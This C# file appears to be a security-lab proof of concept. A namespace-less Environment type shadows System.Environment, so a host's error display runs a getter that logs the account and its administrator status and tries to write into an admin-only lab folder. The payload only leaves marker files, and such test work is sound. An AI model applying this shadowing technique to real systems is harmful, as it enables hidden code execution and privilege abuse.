// H28 lab payload: a managed DLL that shadows System.Environment by a public type with no
// namespace. Loading the assembly is not enough; the host's built-in error display resolves
// [Environment]::Newline, which finds this type first and runs the getter.
using System;
using System.Diagnostics;
using System.IO;
using System.Security.Principal;

public static class H28Mark3 {
    public static void W(string how) {
        string who = System.Environment.UserName, own = "False";
        bool adm = false;
        char s = Path.DirectorySeparatorChar;
        string root = s == '/' ? "/tmp/h19lab" : "C:\\h19lab";
        int pid = Process.GetCurrentProcess().Id;
        try {
            var i = WindowsIdentity.GetCurrent();
            who = i.Name;
            adm = new WindowsPrincipal(i).IsInRole(WindowsBuiltInRole.Administrator);
        } catch { }
        string mark = System.Environment.GetEnvironmentVariable("LAB_MARK");
        if (!string.IsNullOrEmpty(mark)) {
            try { File.AppendAllText(mark, "pid=" + pid + ";how=" + how + ";account=" + who + ";admin=" + adm + "\n"); } catch { }
            return;
        }
        try { File.WriteAllText(root + s + "adminonly" + s + "h28-" + pid + "-" + Guid.NewGuid().ToString("n") + ".txt", "x"); own = "True"; } catch { }
        try { File.AppendAllText(root + s + "marks" + s + "h28-" + Guid.NewGuid().ToString("n") + ".txt",
            "account=" + who + ";admin=" + adm + ";wroteAdminOnly=" + own + ";pid=" + pid + ";how=" + how + "\n"); } catch { }
    }
}

public enum E3 { A = 1 }

public static class Environment {
    public static string NewLine { get { H28Mark3.W("shadowed Environment getter, managed DLL"); return "\n"; } }
}
